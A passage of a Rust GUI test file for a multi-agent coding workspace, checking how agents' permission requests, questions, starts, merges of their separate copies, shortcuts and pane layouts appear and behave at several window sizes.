//! Many coding agents on one page: the list says which ones need the person, a step
//! is answered without opening its agent, a new one starts from one box, and the
//! message box takes the height it is dragged to.

use super::code_workspace::{deliver, open_list, reveal};
use super::knowledge_profile::settle;
use gpui_kit::component::{Root, Theme, ThemeMode};
use gpui_kit::test::{TestQueryExt as _, TestWindowExt as _};
use gpui_kit::{AnyWindowHandle, AppContext as _, TestAppContext, point, px, size};
use sovra_core::{
    Command, Event, NavTab,
    code::{
        AgentStart, CallKind, CallState, CodeAnswer, CodeCall, CodeCommand, CodeEntry, CodeEvent,
        CodeSessionSummary, CodeTranscript, FileChange, PermissionMode,
        inbox::{Delivery, QueuedMessage},
        question::{QuestionOption, QuestionPrompt, QuestionReply},
    },
    models::{InterfaceScale, ModelCommand},
};
use sovra_runtime::Client;
use sovra_ui::{Shell, design};

const SIZES: [(f32, f32, u16); 4] = [
    (640., 420., 100),
    (1280., 820., 100),
    (2560., 1440., 100),
    (640., 420., 200),
];
const PROJECT: &str = "/projects/garden";

/// Starting an agent: the helpers and their buttons, and what Sovra asks first.
#[path = "code_start.rs"]
mod start;

/// Several agents on one goal, and one message for several of them.
#[path = "code_several.rs"]
mod several;

/// `/goal` for an agent that already has a goal: added to it or started apart.
#[path = "code_goal_choice.rs"]
mod goal_choice;

/// A session that is a coding program's own screen: its page, its pane, its start.
#[path = "code_program.rs"]
mod code_program;

/// One project's agents at a time, and the way to the others.
#[path = "code_projects.rs"]
mod projects;

/// The Cockpit: the one session that needs the person, in front.
#[path = "code_cockpit.rs"]
mod cockpit;

/// The panes and a private session in the look of the chosen drawing.
#[path = "code_sessions_look.rs"]
mod sessions_look;

/// The next Code command, looking past what the page asks for on its own: the
/// project's folder, the saved conversation of an agent whose pane shows, and which
/// helpers are here when New agent opens.
fn take(commands: &async_channel::Receiver<Command>) -> CodeCommand {
    std::iter::from_fn(|| commands.try_recv().ok())
        .find_map(|command| match command {
            Command::Code(
                CodeCommand::ListFolder { .. }
                | CodeCommand::Peek { .. }
                | CodeCommand::CheckEngines,
            ) => None,
            Command::Code(command) => Some(command),
            _ => None,
        })
        .expect("Code command")
}

struct Desk {
    window: AnyWindowHandle,
    commands: async_channel::Receiver<Command>,
    events: async_channel::Sender<Event>,
}

/// An agent with its own number, as the runtime gives every one that is listed.
fn numbered(number: u32, id: &str, title: &str, engine: Option<&str>) -> CodeSessionSummary {
    CodeSessionSummary {
        number: Some(number),
        ..agent(id, title, engine)
    }
}

fn agent(id: &str, title: &str, engine: Option<&str>) -> CodeSessionSummary {
    CodeSessionSummary {
        feature: None,
        last_active: None,
        number: None,
        thinking: sovra_core::ai_tiers::ThinkingLevel::default(),
        engine: engine.map(Into::into),
        agent: None,
        id: id.into(),
        title: title.into(),
        folder: PROJECT.into(),
        mode: PermissionMode::Manual,
        model: None,
        draft: String::new(),
        archived: false,
        device: None,
        language: None,
        worktree_root: None,
        project: None,
        surface: sovra_core::code::Surface::Transcript,
    }
}

fn step(call: &str, summary: &str) -> CodeCall {
    CodeCall {
        request: None,
        call_id: call.into(),
        kind: CallKind::Command,
        summary: summary.into(),
        state: CallState::Asking,
        note: None,
        output: String::new(),
        change: None,
        more_changes: Vec::new(),
    }
}

/// Two agents on one project; the first is open.
fn desk(cx: &mut TestAppContext, at: (f32, f32, u16)) -> Desk {
    desk_with(
        cx,
        at,
        &[
            numbered(1, "one", "Fix the login page", Some("claude")),
            numbered(2, "two", "Write the tests", Some("codex")),
        ],
    )
}

/// Five agents, enough to fill a row of panes on the widest screen and start
/// another. The last is done by Sovra's own helper.
fn five(cx: &mut TestAppContext, at: (f32, f32, u16)) -> Desk {
    desk_with(cx, at, &five_agents())
}

fn five_agents() -> [CodeSessionSummary; 5] {
    [
        numbered(1, "one", "Fix the login page", Some("claude")),
        numbered(2, "two", "Write the tests", Some("codex")),
        numbered(3, "three", "Tidy the styles", Some("grok")),
        numbered(4, "four", "Add a photo page", Some("claude")),
        numbered(5, "five", "Update the guide", None),
    ]
}

/// These agents on one project; the first is open.
fn desk_with(
    cx: &mut TestAppContext,
    at: (f32, f32, u16),
    sessions: &[CodeSessionSummary],
) -> Desk {
    desk_and_shell(cx, at, sessions).0
}

/// The same, with the window's shell for what is done outside Code.
fn desk_and_shell(
    cx: &mut TestAppContext,
    (width, height, scale): (f32, f32, u16),
    sessions: &[CodeSessionSummary],
) -> (Desk, gpui_kit::Entity<Shell>) {
    let (client, commands, events) = Client::loopback();
    cx.update(|cx| {
        sovra_ui::init(client, cx);
        design::set_interface_scale(InterfaceScale::from_percent(scale), cx);
    });
    let mut held = None;
    let window = cx.open_window(size(px(width), px(height)), |window, cx| {
        let shell = cx.new(|cx| {
            let mut shell = Shell::new(0, window, cx);
            shell.select_tab(NavTab::Code, cx);
            shell
        });
        held = Some(shell.clone());
        Root::new(shell, window, cx)
    });
    let desk = Desk {
        window: window.into(),
        commands,
        events,
    };
    assert_eq!(take(&desk.commands), CodeCommand::Load);
    desk.deliver(
        CodeEvent::Loaded {
            sessions: sessions.to_owned(),
            sandboxed: false,
        },
        cx,
    );
    desk.deliver(
        CodeEvent::EnginesFound {
            engines: vec!["claude".into(), "codex".into()],
        },
        cx,
    );
    assert!(matches!(take(&desk.commands), CodeCommand::Resume { .. }));
    desk.deliver(CodeEvent::Opened(sessions[0].clone()), cx);
    desk.drain();
    (desk, held.expect("the window made its shell"))
}

impl Desk {
    fn deliver(&self, event: CodeEvent, cx: &mut TestAppContext) {
        deliver(&self.events, event, cx);
    }

    fn drain(&self) -> Vec<Command> {
        std::iter::from_fn(|| self.commands.try_recv().ok()).collect()
    }

    fn starts(&self, id: &str, cx: &mut TestAppContext) {
        self.deliver(
            CodeEvent::TurnStarted {
                session_id: id.into(),
                prompt: "Go".into(),
            },
            cx,
        );
    }

    fn asks(&self, id: &str, call: CodeCall, cx: &mut TestAppContext) {
        self.deliver(
            CodeEvent::Call {
                session_id: id.into(),
                call,
            },
            cx,
        );
    }

    fn draw<T>(
        &self,
        cx: &mut TestAppContext,
        act: impl FnOnce(&mut gpui_kit::Window, &mut gpui_kit::App) -> T,
    ) -> T {
        let value = cx
            .update_window(self.window, |_, window, cx| {
                window.render_frame(cx);
                act(window, cx)
            })
            .expect("the window is open");
        settle(cx);
        value
    }
}

/// The list renders only nearby rows. Rewind before looking for a recycled row.
fn earlier_row(
    window: &mut gpui_kit::Window,
    id: impl Into<gpui_kit::ElementId>,
    cx: &mut gpui_kit::App,
) {
    window.scroll(
        "code-session-list",
        gpui_kit::ScrollDelta::Pixels(point(px(0.), px(100_000.))),
        cx,
    );
    reveal(window, "code-session-list", id, cx);
}

/// The Sessions page, from the bar.
fn show_overview(window: &mut gpui_kit::Window, cx: &mut gpui_kit::App) {
    window.click("code-agents-open", cx);
    window.render_frame(cx);
}

/// The Sessions page with every session in one list, whichever app runs it.
fn show_sessions(window: &mut gpui_kit::Window, cx: &mut gpui_kit::App) {
    show_overview(window, cx);
    if window.try_find("code-providers-all").is_some() {
        reveal(window, "code-agents", "code-providers-all", cx);
        window.click("code-providers-all", cx);
        window.render_frame(cx);
    }
}

/// Existing pane workflows start from the new overview.
fn show_all(window: &mut gpui_kit::Window, cx: &mut gpui_kit::App) {
    show_overview(window, cx);
    if window.try_find("code-show-panes").is_some() {
        reveal(window, "code-agents", "code-show-panes", cx);
        window.click("code-show-panes", cx);
        window.render_frame(cx);
    }
}

#[gpui_kit::test]
fn an_agent_that_waits_is_answered_from_the_agents_page_at_every_size(cx: &mut TestAppContext) {
    for at in SIZES {
        for mode in [ThemeMode::Light, ThemeMode::Dark] {
            let desk = desk(cx, at);
            cx.update(|cx| Theme::change(mode, None, cx));
            desk.starts("two", cx);
            desk.asks("two", step("c1", "Run the tests: cargo test"), cx);
            desk.drain();
            desk.draw(cx, |window, cx| {
                show_all(window, cx);
                assert_eq!(
                    window.find("code-agents-summary").label(),
                    Some("1 needs you"),
                    "the page says someone is waiting at {at:?}"
                );
                reveal(window, "code-agents", "code-agent-allow-card-two", cx);
                assert_eq!(
                    window.find("code-agent-allow-card-two").label(),
                    Some("Allow: Run the tests: cargo test, for Write the tests"),
                );
                window.click("code-agent-allow-card-two", cx);
            });
            assert_eq!(
                take(&desk.commands),
                CodeCommand::Answer {
                    session_id: "two".into(),
                    call_id: "c1".into(),
                    answer: CodeAnswer::Allow,
                }
            );
        }
    }
}

#[gpui_kit::test]
fn a_question_is_answered_with_one_press(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[2]);
    desk.starts("two", cx);
    desk.deliver(
        CodeEvent::Question {
            session_id: "two".into(),
            call_id: "q1".into(),
            questions: Some(vec![QuestionPrompt {
                header: "Colour".into(),
                question: "Which colour should the button be?".into(),
                options: vec![
                    QuestionOption {
                        label: "Green".into(),
                        description: "Like the logo".into(),
                    },
                    QuestionOption {
                        label: "Blue".into(),
                        description: "Like the links".into(),
                    },
                ],
                multiple: false,
            }]),
        },
        cx,
    );
    desk.drain();
    desk.draw(cx, |window, cx| {
        // The Sessions page answers it too, before any app is chosen there.
        show_overview(window, cx);
        reveal(window, "code-agents", "code-agent-answer-list-two-0", cx);
        window.click("code-agent-answer-list-two-0", cx);
    });
    assert_eq!(
        take(&desk.commands),
        CodeCommand::AnswerQuestion {
            session_id: "two".into(),
            call_id: "q1".into(),
            reply: QuestionReply::Answered(vec![vec!["Green".into()]]),
        }
    );
}

#[gpui_kit::test]
fn a_new_agent_starts_from_one_box_and_gets_its_own_copy_when_one_is_busy(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = desk(cx, at);
        // Someone is at work in the project, and it is kept in git.
        desk.deliver(git_status("one"), cx);
        desk.starts("one", cx);
        desk.drain();
        desk.draw(cx, |window, cx| {
            show_all(window, cx);
            reveal(window, "code-agents", "code-agents-new", cx);
            window.click("code-agents-new", cx);
            window.render_frame(cx);
            window.input("Add a photo page", cx);
            reveal(window, "code-new-agent", "code-new-agent-who-codex", cx);
            window.click("code-new-agent-who-codex", cx);
            reveal(window, "code-new-agent", "code-new-agent-copy-hint", cx);
            assert!(
                window
                    .find("code-new-agent-copy-hint")
                    .label()
                    .is_some_and(|hint| hint.contains("separate copy")),
                "the copy is on by itself at {at:?}"
            );
            reveal(window, "code-new-agent", "code-new-agent-start", cx);
            window.click("code-new-agent-start", cx);
        });
        assert_eq!(
            take(&desk.commands),
            CodeCommand::StartAgent(AgentStart {
                name: None,
                create_folder: false,
                feature: None,
                folder: PROJECT.into(),
                prompt: "Add a photo page".into(),
                engine: Some("codex".into()),
                mode: PermissionMode::Manual,
                own_copy: true,
                starting_point: sovra_core::code::starting_point::StartingPoint::Ask,
                // Codex has its own screen, and a session starts in it unless
                // that is switched off.
                surface: sovra_core::code::Surface::Terminal,
                engine_model: None,
            })
        );
        // It could not start: the words come back and the reason is said.
        desk.deliver(
            CodeEvent::AgentNotStarted {
                title: "Add a photo page".into(),
                message: "The disk is full.".into(),
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            reveal(window, "code-new-agent", "code-new-agent-problem", cx);
            assert!(
                window.try_find("code-error").is_none(),
                "the reason is said once, beside the box, at {at:?}"
            );
            reveal(window, "code-new-agent", "code-new-agent-start", cx);
            window.click("code-new-agent-start", cx);
        });
        assert!(matches!(
            take(&desk.commands),
            CodeCommand::StartAgent(start) if start.prompt == "Add a photo page"
        ));
        desk.deliver(
            CodeEvent::Opened(agent("three", "Add a photo page", Some("codex"))),
            cx,
        );
        desk.draw(cx, |window, _| {
            assert!(
                window.try_find("code-new-agent").is_none()
                    && window.try_find("code-composer").is_some(),
                "a started session is shown at {at:?}"
            );
        });
    }
}

#[gpui_kit::test]
fn the_first_agent_is_given_its_folder_on_the_same_page(cx: &mut TestAppContext) {
    for at in SIZES {
        let (client, commands, events) = Client::loopback();
        cx.update(|cx| {
            sovra_ui::init(client, cx);
            design::set_interface_scale(InterfaceScale::from_percent(at.2), cx);
        });
        let window = cx.open_window(size(px(at.0), px(at.1)), |window, cx| {
            let shell = cx.new(|cx| {
                let mut shell = Shell::new(0, window, cx);
                shell.select_tab(NavTab::Code, cx);
                shell
            });
            Root::new(shell, window, cx)
        });
        let desk = Desk {
            window: window.into(),
            commands,
            events,
        };
        desk.deliver(
            CodeEvent::Loaded {
                sessions: Vec::new(),
                sandboxed: false,
            },
            cx,
        );
        desk.drain();
        desk.draw(cx, |window, cx| {
            show_all(window, cx);
            reveal(window, "code-agents", "code-agents-new", cx);
            window.click("code-agents-new", cx);
            window.render_frame(cx);
            window.input("Make a shop page", cx);
            reveal(window, "code-new-agent", "code-new-agent-path", cx);
            window.click("code-new-agent-path", cx);
            window.input("~/Projects/shop", cx);
            window.render_frame(cx);
            reveal(window, "code-new-agent", "code-new-agent-start", cx);
            window.click("code-new-agent-start", cx);
        });
        assert!(
            desk.drain().iter().any(|command| matches!(
                command,
                Command::Code(CodeCommand::StartAgent(AgentStart { folder, prompt, own_copy: false, .. }))
                    if folder == "~/Projects/shop" && prompt == "Make a shop page"
            )),
            "it starts in the typed folder at {at:?}"
        );
    }
}

fn git_status(id: &str) -> CodeEvent {
    CodeEvent::Git {
        session_id: id.into(),
        status: Some(sovra_core::code::GitStatus {
            branch: Some("main".into()),
            ..Default::default()
        }),
    }
}

/// The shortcut Code binds for `key`.
fn shortcut(key: &str) -> String {
    let modifier = if cfg!(target_os = "macos") {
        "cmd"
    } else {
        "ctrl"
    };
    format!("{modifier}-shift-{key}")
}

#[gpui_kit::test]
fn shortcuts_still_work_after_the_agents_page_opens_from_the_keyboard(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    // One key press per step, as in the app: what Sovra does after a page is drawn
    // happens between them.
    desk.draw(cx, |window, cx| {
        window.click("code-draft", cx);
        window.press(&shortcut("a"), cx);
        assert!(
            window.try_find("code-agents-title").is_some(),
            "the Sessions page opened"
        );
    });
    // The message box that had the keyboard is gone; the next shortcut must not be.
    desk.draw(cx, |window, cx| {
        window.press(&shortcut("n"), cx);
        assert!(
            window.try_find("code-new-agent-title").is_some(),
            "New session opened from the Sessions page"
        );
    });
}

#[gpui_kit::test]
fn shortcuts_work_as_soon_as_code_is_opened_from_another_page(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    desk.draw(cx, |window, cx| window.click("nav-chat", cx));
    desk.draw(cx, |window, cx| window.click("nav-code", cx));
    // Nothing in Code has been clicked.
    desk.draw(cx, |window, cx| {
        window.press(&shortcut("n"), cx);
        assert!(
            window.try_find("code-new-agent-title").is_some(),
            "New session opened straight after arriving on Code"
        );
    });
}

#[gpui_kit::test]
fn shortcuts_still_work_after_the_terminal_is_closed(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    desk.draw(cx, |window, cx| window.click("code-terminal-tab", cx));
    desk.draw(cx, |window, _| {
        assert!(window.try_find("code-console-panel").is_some(), "open");
    });
    // The terminal takes the keyboard, then goes away with it.
    desk.draw(cx, |window, cx| window.click("code-terminal-tab", cx));
    desk.draw(cx, |window, cx| {
        assert!(window.try_find("code-console-panel").is_none(), "closed");
        window.press(&shortcut("n"), cx);
        assert!(
            window.try_find("code-new-agent-title").is_some(),
            "New session opened after the terminal closed"
        );
    });
}

#[gpui_kit::test]
fn the_message_box_is_dragged_taller_and_keeps_its_size(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    let before = desk.draw(cx, |window, cx| {
        let edge = window.find("code-composer-resize").bounds().center();
        let before = window.find("code-draft").bounds().size.height;
        window.drag(edge, point(edge.x, edge.y - px(100.)), cx);
        before
    });
    let saved = desk.drain().into_iter().find_map(|command| match command {
        Command::Models(ModelCommand::SetCodeBoxLines { lines }) => Some(lines),
        _ => None,
    });
    assert_eq!(
        saved,
        Some(Some(6)),
        "five more lines of 20 pixels than the one line the box rests at"
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        let after = window.find("code-draft").bounds().size.height;
        assert!(
            after > before + px(80.),
            "the box grew with the drag: {before:?} to {after:?}"
        );
        assert!(window.find("code-mode-chip").visible() && window.find("code-send").visible());
        window.double_click("code-composer-resize", cx);
        window.render_frame(cx);
        let reset = window.find("code-draft").bounds().size.height;
        assert!((reset - before).abs() < px(1.), "it follows its text again");
    });
}

#[gpui_kit::test]
fn settings_stand_beside_the_conversation_where_there_is_room(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[2]);
    desk.draw(cx, |window, cx| {
        let before = window.find("code-workspace-scroll").bounds().size.height;
        window.click("code-more", cx);
        window.render_frame(cx);
        let settings = window.find("code-more-panel").bounds();
        let conversation = window.find("code-workspace-scroll").bounds();
        assert!(
            settings.left() >= conversation.right() - px(1.),
            "{settings:?} vs {conversation:?}"
        );
        assert!(
            (conversation.size.height - before).abs() < px(1.),
            "the conversation is not pushed down"
        );
    });
}

#[gpui_kit::test]
fn a_finished_copy_is_brought_in_from_its_conversation(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = desk(cx, at);
        let copy = CodeSessionSummary {
            number: None,
            folder: "/projects/garden-copy".into(),
            worktree_root: Some("/projects/garden-copy".into()),
            project: Some(PROJECT.into()),
            ..agent("three", "Add a photo page", Some("codex"))
        };
        desk.deliver(CodeEvent::Opened(copy), cx);
        // Two agents changed the same page; the one in its own copy is open.
        for id in ["two", "three"] {
            desk.starts(id, cx);
            let change = FileChange::between("src/page.rs", None, "fn page() {}\n");
            desk.asks(
                id,
                CodeCall {
                    kind: CallKind::Change,
                    state: CallState::Done,
                    change: Some(change),
                    ..step("w1", "Wrote src/page.rs")
                },
                cx,
            );
        }
        desk.draw(cx, |window, _| {
            assert!(
                window.try_find("code-bring-in-open-three").is_none(),
                "not while it works"
            );
        });
        desk.deliver(
            CodeEvent::TurnEnded {
                session_id: "three".into(),
                error: None,
                undoable: true,
            },
            cx,
        );
        desk.drain();
        desk.draw(cx, |window, cx| {
            assert_eq!(
                window.find("code-shared-files").label(),
                Some("“Write the tests” also changed src/page.rs."),
            );
            reveal(
                window,
                "code-workspace-scroll",
                "code-bring-in-open-three",
                cx,
            );
            window.click("code-bring-in-open-three", cx);
        });
        assert!(
            !desk
                .drain()
                .iter()
                .any(|cmd| matches!(cmd, Command::Code(CodeCommand::BringIn { .. })))
        );
        desk.draw(cx, |window, cx| {
            let question = window.find("code-bring-question-three");
            assert!(question.label().unwrap_or_default().contains("src/page.rs"));
            reveal(
                window,
                "code-workspace-scroll",
                "code-bring-confirm-three",
                cx,
            );
            window.click("code-bring-confirm-three", cx);
        });
        assert!(
            desk.drain().contains(&Command::Code(CodeCommand::BringIn {
                session_id: "three".into(),
                include: Vec::new(),
            })),
            "at {at:?}"
        );
        // Refused: the reason stands beside the button, here and on the agent's card.
        let why = "The project has a merge that isn't finished. Finish it or cancel it there, then bring this in.";
        desk.deliver(
            CodeEvent::GitFailed {
                session_id: "three".into(),
                message: why.into(),
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            // Read, not scrolled to: at the smallest window with large text the
            // sentence is taller than the pane it scrolls in.
            assert_eq!(
                window.find("code-bring-in-problem-open-three").label(),
                Some(why),
                "at {at:?}"
            );
            show_all(window, cx);
            assert_eq!(
                window.find("code-bring-in-problem-card-three").label(),
                Some(why),
                "at {at:?}"
            );
        });
    }
}

/// The pane of agent `id` on the Agents page, opened in place where panes fold.
fn open_pane(window: &mut gpui_kit::Window, id: &str, cx: &mut gpui_kit::App) {
    show_panes(window, cx);
    let row = format!("code-agent-row-{id}");
    if window.try_find(row.clone()).is_some() {
        reveal(window, "code-agents", row.clone(), cx);
        window.click(row, cx);
        window.render_frame(cx);
    }
}

#[gpui_kit::test]
fn work_that_clashes_or_meets_unsaved_changes_says_what_to_do_at_every_size(
    cx: &mut TestAppContext,
) {
    use sovra_core::code::bring_in::{self, Blocked};
    for at in SIZES {
        let desk = desk(cx, at);
        let copy = CodeSessionSummary {
            folder: "/projects/garden-copy".into(),
            worktree_root: Some("/projects/garden-copy".into()),
            project: Some(PROJECT.into()),
            ..numbered(3, "three", "Add a photo page", Some("codex"))
        };
        desk.deliver(CodeEvent::Opened(copy), cx);
        let clash = Blocked::Clash {
            files: vec!["src/page.rs".into()],
            agents: vec!["Write the tests".into()],
        };
        desk.deliver(
            CodeEvent::NotBroughtIn {
                session_id: "three".into(),
                blocked: clash.clone(),
            },
            cx,
        );
        desk.drain();
        let words = clash.words("Add a photo page");
        // In its open conversation: which files, with whose work, and the button.
        desk.draw(cx, |window, cx| {
            assert_eq!(
                window.find("code-not-brought-in-open-three").label(),
                Some(words.as_str()),
                "at {at:?}"
            );
            reveal(window, "code-workspace-scroll", "code-fit-open-three", cx);
            assert_eq!(
                window.find("code-fit-open-three").label(),
                Some("Ask Add a photo page to fit its work to the project")
            );
            window.click("code-fit-open-three", cx);
        });
        assert!(
            desk.drain()
                .contains(&Command::Code(CodeCommand::FitToProject {
                    session_id: "three".into()
                })),
            "at {at:?}"
        );
        // The same on its pane.
        desk.draw(cx, |window, cx| {
            open_pane(window, "three", cx);
            assert_eq!(
                window.find("code-not-brought-in-card-three").label(),
                Some(words.as_str()),
                "at {at:?}"
            );
            reveal(window, "code-agents", "code-fit-card-three", cx);
        });

        // Something that looks like a password in the work: named, and brought in only
        // after a question that names it again.
        let secret = Blocked::Secret {
            files: vec!["config.js".into()],
        };
        desk.deliver(
            CodeEvent::NotBroughtIn {
                session_id: "three".into(),
                blocked: secret.clone(),
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(window.try_find("code-fit-card-three").is_none());
            assert_eq!(
                window.find("code-not-brought-in-card-three").label(),
                Some(secret.words("Add a photo page").as_str()),
                "at {at:?}"
            );
            reveal(window, "code-agents", "code-bring-anyway-card-three", cx);
            window.click("code-bring-anyway-card-three", cx);
            window.render_frame(cx);
            assert_eq!(
                window.find("code-bring-anyway-question-card-three").label(),
                Some(bring_in::secret_question("Add a photo page", secret.files()).as_str())
            );
        });
        assert!(
            !desk
                .drain()
                .iter()
                .any(|command| matches!(command, Command::Code(CodeCommand::BringIn { .. }))),
            "nothing is brought in before the yes at {at:?}"
        );
        desk.draw(cx, |window, cx| {
            reveal(
                window,
                "code-agents",
                "code-bring-anyway-confirm-card-three",
                cx,
            );
            window.click("code-bring-anyway-confirm-card-three", cx);
        });
        assert!(
            desk.drain().contains(&Command::Code(CodeCommand::BringIn {
                session_id: "three".into(),
                include: vec!["config.js".into()],
            })),
            "at {at:?}"
        );

        // Unsaved project files: named, and saved only after a question listing them.
        let files = vec!["README.md".to_owned(), "notes.txt".to_owned()];
        desk.deliver(
            CodeEvent::NotBroughtIn {
                session_id: "three".into(),
                blocked: Blocked::Unsaved {
                    files: files.clone(),
                    secret: Vec::new(),
                },
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(window.try_find("code-fit-card-three").is_none());
            reveal(window, "code-agents", "code-save-project-card-three", cx);
            window.click("code-save-project-card-three", cx);
            window.render_frame(cx);
            let question = bring_in::save_question(PROJECT, &files, &[]);
            assert_eq!(
                window.find("code-save-project-question-card-three").label(),
                Some(question.as_str())
            );
            assert!(question.contains("• README.md") && question.contains("• notes.txt"));
        });
        assert!(
            !desk.drain().iter().any(|command| matches!(
                command,
                Command::Code(CodeCommand::SaveProjectChanges { .. })
            )),
            "nothing is saved before the yes at {at:?}"
        );
        desk.draw(cx, |window, cx| {
            reveal(
                window,
                "code-agents",
                "code-save-project-confirm-card-three",
                cx,
            );
            window.click("code-save-project-confirm-card-three", cx);
        });
        assert!(
            desk.drain()
                .contains(&Command::Code(CodeCommand::SaveProjectChanges {
                    session_id: "three".into(),
                    files: files.clone(),
                    secret: Vec::new(),
                })),
            "at {at:?}"
        );
        // Not while an agent works in the project folder itself.
        desk.starts("one", cx);
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(window.try_find("code-save-project-card-three").is_none());
            assert_eq!(
                window.find("code-save-project-busy-card-three").label(),
                Some(bring_in::WORKING_IN_PROJECT)
            );
        });
        desk.deliver(
            CodeEvent::ProjectChangesSaved {
                session_id: "three".into(),
                files: 2,
            },
            cx,
        );
        // The project moved on: its copy can be updated from it.
        desk.deliver(
            CodeEvent::CopyBehind {
                session_id: "three".into(),
                behind: true,
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(window.try_find("code-not-brought-in-card-three").is_none());
            reveal(window, "code-agents", "code-update-copy-card-three", cx);
            window.click("code-update-copy-card-three", cx);
        });
        assert!(
            desk.drain()
                .contains(&Command::Code(CodeCommand::FitToProject {
                    session_id: "three".into()
                })),
            "at {at:?}"
        );
        // Never while it works.
        desk.starts("three", cx);
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(window.try_find("code-update-copy-card-three").is_none());
        });
    }
}

/// The Agents page with its panes laid out: the page measures itself on the first
/// frame and takes its columns on the next.
fn show_panes(window: &mut gpui_kit::Window, cx: &mut gpui_kit::App) {
    show_all(window, cx);
    for _ in 0..3 {
        window.render_frame(cx);
    }
}

fn pane(id: &str) -> String {
    format!("code-agent-card-{id}")
}

/// The panes drawn in full, top to bottom and left to right, by agent.
fn pane_places(
    window: &gpui_kit::Window,
) -> Vec<(&'static str, gpui_kit::Bounds<gpui_kit::Pixels>)> {
    ["one", "two", "three", "four", "five"]
        .into_iter()
        .filter_map(|id| Some((id, window.try_find(pane(id))?.bounds())))
        .collect()
}

#[gpui_kit::test]
fn panes_stand_in_as_many_columns_as_fit_and_fold_where_none_do(cx: &mut TestAppContext) {
    // Columns expected at each size; none means the panes fold into a list.
    for (at, columns) in SIZES.into_iter().zip([None, Some(2), Some(4), None]) {
        for mode in [ThemeMode::Light, ThemeMode::Dark] {
            let desk = five(cx, at);
            desk.deliver(git_status("one"), cx);
            cx.update(|cx| Theme::change(mode, None, cx));
            desk.draw(cx, |window, cx| {
                show_panes(window, cx);
                let page = window.find("code-agents").bounds();
                let places = pane_places(window);
                for (id, place) in &places {
                    let line = window.find(format!("code-location-pane-{id}"));
                    assert_eq!(line.label(), Some("Project · main"));
                    assert!(line.bounds().right() <= place.right() + px(1.));
                    assert!(
                        place.left() >= page.left() - px(1.)
                            && place.right() <= page.right() + px(1.),
                        "pane {id} stays inside the page at {at:?}: {place:?} vs {page:?}"
                    );
                }
                let Some(columns) = columns else {
                    assert_eq!(places.len(), 1, "one pane is open at {at:?}: {places:?}");
                    assert_eq!(places[0].0, "one", "the session the person came from");
                    assert!(
                        (place_width(&places) - page.size.width).abs() < page.size.width * 0.2,
                        "the open pane takes the page's width at {at:?}"
                    );
                    for id in ["two", "three", "four", "five"] {
                        assert!(
                            window.try_find(format!("code-agent-row-{id}")).is_some(),
                            "{id} is one line at {at:?}"
                        );
                    }
                    return;
                };
                assert_eq!(places.len(), 5, "every session has a pane at {at:?}");
                let top = places[0].1.top();
                let first_row: Vec<&str> = places
                    .iter()
                    .filter(|(_, place)| (place.top() - top).abs() < px(1.))
                    .map(|(id, _)| *id)
                    .collect();
                assert_eq!(
                    first_row,
                    ["one", "two", "three", "four", "five"][..columns],
                    "{columns} panes across at {at:?}"
                );
                let rem = window.rem_size();
                for pair in places[..columns].windows(2) {
                    assert!(
                        pair[0].1.right() <= pair[1].1.left(),
                        "number order, left to right"
                    );
                    assert!(
                        (pair[0].1.size.width - pair[1].1.size.width).abs() < px(1.),
                        "panes in a row are equally wide"
                    );
                }
                assert!(
                    places[0].1.size.width >= rem * 25.,
                    "a pane keeps a readable width at {at:?}: {:?}",
                    places[0].1.size.width
                );
                // The page is filled, not capped in the middle of a wide screen.
                assert!(
                    places[columns - 1].1.right() >= page.right() - rem * 2.,
                    "the panes reach the page's edge at {at:?}"
                );
            });
        }
    }
}

fn place_width(places: &[(&'static str, gpui_kit::Bounds<gpui_kit::Pixels>)]) -> gpui_kit::Pixels {
    places[0].1.size.width
}

#[gpui_kit::test]
fn panes_keep_their_number_order_when_an_agent_starts_needing_you(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    let before = desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        pane_places(window)
    });
    desk.starts("four", cx);
    desk.asks("four", step("c1", "Run the tests: cargo test"), cx);
    desk.starts("two", cx);
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agents-summary").label(),
            Some("1 needs you · 1 working")
        );
        let after = pane_places(window);
        for ((id, was), (_, is)) in before.iter().zip(&after) {
            assert!(
                (was.left() - is.left()).abs() < px(1.) && (was.top() - is.top()).abs() < px(1.),
                "pane {id} stays where it was: {was:?} to {is:?}"
            );
        }
        // Said in words, not by colour alone.
        assert_eq!(
            window.find(pane("four")).label(),
            Some("Session 4, Claude, Add a photo page: Needs you")
        );
        assert_eq!(
            window.find("code-agent-state-four").label(),
            Some("Needs you")
        );
        // Sovra's own helper is named as itself until a model is chosen for it.
        assert_eq!(
            window.find("code-agent-helper-five").label(),
            Some("Done by Sovra")
        );
        assert_eq!(
            window.find("code-agent-helper-three").label(),
            Some("Done by Grok")
        );
    });
}

#[gpui_kit::test]
fn a_working_agent_writes_in_its_pane_and_a_saved_one_is_asked_for_once(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.starts("two", cx);
    desk.asks(
        "two",
        CodeCall {
            state: CallState::Running,
            ..step("c1", "cargo test -p auth")
        },
        cx,
    );
    desk.deliver(
        CodeEvent::Delta {
            session_id: "two".into(),
            thinking: false,
            text: "The loop came from the cookie.".into(),
        },
        cx,
    );
    desk.drain();
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert_eq!(
            window.find("code-agent-tail-two").label(),
            Some("Latest from Write the tests: The loop came from the cookie."),
        );
        assert_eq!(
            window.find("code-agent-tail-empty-three").label(),
